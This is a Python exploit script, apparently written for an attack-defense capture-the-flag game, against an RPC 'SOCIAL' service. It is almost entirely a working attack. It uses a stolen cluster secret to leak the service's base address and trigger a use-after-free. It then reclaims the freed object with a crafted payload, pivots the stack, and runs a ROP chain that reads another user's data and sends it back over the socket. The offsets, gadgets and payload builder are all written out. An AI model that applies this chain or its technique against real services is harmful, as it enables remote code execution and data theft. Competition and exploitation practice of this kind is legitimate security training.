#!/usr/bin/env python3
"""v4 second stage: RCE inside the SOCIAL service over RPC, combat exfil.

Chain (all framed with the stolen cluster_secret, sid=SOCIAL):

  1. PROFILE_STYLE (op 9) caches a StyleView for the caller and *leaks* its
     dispatch pointer in the reply -> SOCIAL PIE base.
  2. PROFILE_STYLE again frees the old StyleView but leaves the map slot
     dangling (use-after-free).
  3. PROFILE_APPLY (op 10) reclaims the freed object with the RPC payload;
     `view->apply` (offset 8) is attacker-controlled -> controlled indirect
     call. `PIVOT` (lea 0x1000(%rdi),%rsp; ret) pivots into our ROP.

The ROP calls `db_read_about(target_uid, g_dump_buf, cap)` and then sends the
result to the *attacker's own connection* with
`send(fd, buf, cap, MSG_NOSIGNAL)` over candidate fds, so the flag comes back
over the RPC (through the Front RCE tunnel in real combat) instead of the
victim's docker logs. `send` + MSG_NOSIGNAL keeps non-client fds harmless.

Offsets are for the shipped build; re-derive after a source change.
"""
import os, re, socket, struct, sys, time, json
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio

# ---- SOCIAL v4 offsets (shipped build) ------------------------------------
STYLE_PLAIN = 0xA75E0   # style_plain dispatch (fork-per-connection social build)
PIVOT       = 0xA68C0   # social_style_pivot: lea 0x1000(%rdi), %rsp ; ret
POP_RDI     = 0xA65CB
POP_RSI     = 0xA6747
POP_RDX     = 0x18BB53
POP_RCX     = 0xCEF65   # pop rcx ; ret
WRITE_PLT   = 0xA3444   # (unused; kept for parity)
SEND_PLT    = 0xA3444   # GOT relocation maps to `send`
DB_READ     = 0xA7E40   # int db_read_about(uint64_t uid, char* out, size_t cap)
DUMP_BUF    = 0x3F86C0  # char g_dump_buf[1024]

MSG_NOSIGNAL = 0x4040   # MSG_NOSIGNAL|MSG_DONTWAIT: never block on a stray fd
PROFILE_STYLE = 9
PROFILE_APPLY = 10
SID_SOCIAL    = 2
FLAG_RE = re.compile(rb"(?:TEAM\d+_[A-Z0-9]{32}|[A-Z0-9]{31}=)")


def _recvn(sock, n, t=6):
    sock.settimeout(t); b = b""
    while len(b) < n:
        c = sock.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed (%d/%d)" % (len(b), n))
        b += c
    return b


def _rpc(sock, secret, opcode, payload, rid=1):
    sock.sendall(radio.rpc_frame(secret, SID_SOCIAL, opcode, payload, rid=rid))
    hdr = _recvn(sock, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(sock, plen) if plen else b""


def _drain(sock, wait=4.0):
    blob = b""; sock.settimeout(1.0); deadline = time.time() + wait
    while time.time() < deadline:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            if blob:
                break
            continue
        except Exception:
            break
        if not c:
            break
        blob += c
    return blob


def _exfil_chain(base, target_uid, exfil_fds, exfil_len):
    q = lambda *xs: b"".join(struct.pack("<Q", x) for x in xs)
    c = q(base + POP_RDI, target_uid,
          base + POP_RSI, base + DUMP_BUF,
          base + POP_RDX, exfil_len,
          base + DB_READ)
    for fd in exfil_fds:
        c += q(base + POP_RDI, fd,
               base + POP_RSI, base + DUMP_BUF,
               base + POP_RDX, exfil_len,
               base + POP_RCX, MSG_NOSIGNAL,
               base + SEND_PLT)
    return c


def exploit(sock, secret, uid, token, target_uid,
            exfil_fds=range(3, 17), exfil_len=1024, wait=4.0):
    """Trigger the style-cache UAF-RCE over an already-connected RPC socket.

    `sock` may be a direct connection to SOCIAL:9002 or a Front RCE tunnel
    socket pointed at SOCIAL. Returns (social_pie_base, exfil_bytes).
    """
    tok = token.encode() if isinstance(token, str) else token
    tokf = tok.ljust(36, b"\x00")[:36]

    b = _rpc(sock, secret, PROFILE_STYLE, struct.pack("<Q36s512s", uid, tokf, b"x"))
    if b[0] != 0:
        raise RuntimeError("PROFILE_STYLE#1 status %d" % b[0])
    leak = struct.unpack("<Q", b[1:9])[0]
    base = leak - STYLE_PLAIN

    b = _rpc(sock, secret, PROFILE_STYLE, struct.pack("<Q36s512s", uid, tokf, b"y"))
    if b[0] != 0:
        raise RuntimeError("PROFILE_STYLE#2 status %d" % b[0])

    chain = _exfil_chain(base, target_uid, exfil_fds, exfil_len)
    payload = (struct.pack("<Q", uid) + struct.pack("<Q", base + PIVOT) + tokf
               + struct.pack("<I", 0) + b"\x00" * (0x1000 - 56)
               + chain + b"R" * (0x1000 - len(chain)))
    assert len(payload) == 0x2000
    try:
        sock.sendall(radio.rpc_frame(secret, SID_SOCIAL, PROFILE_APPLY, payload, rid=1))
    except Exception:
        pass
    return base, _drain(sock, wait)


if __name__ == "__main__":
    import requests
    HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
    PORT = int(os.environ.get("RADIO_PORT", "8080"))
    sip = radio.service_ip(4, "social")
    secret = radio.find_secret(4)
    s = requests.Session()
    u = "soc%d" % int(time.time())
    s.post("http://%s:%d/register" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    r = s.post("http://%s:%d/login" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    uid = r.json()["user_id"]; tok = s.cookies.get("session")
    s.post("http://%s:%d/profile/me" % (HOST, PORT), json={"about": "FLAG{local_test}"}, timeout=8)
    sock = socket.create_connection((sip, 9002), timeout=8)
    base, blob = exploit(sock, secret, uid, tok, uid)
    print("SOCIAL base =", hex(base))
    print("flags over the RPC connection:", [f.decode() for f in FLAG_RE.findall(blob)])
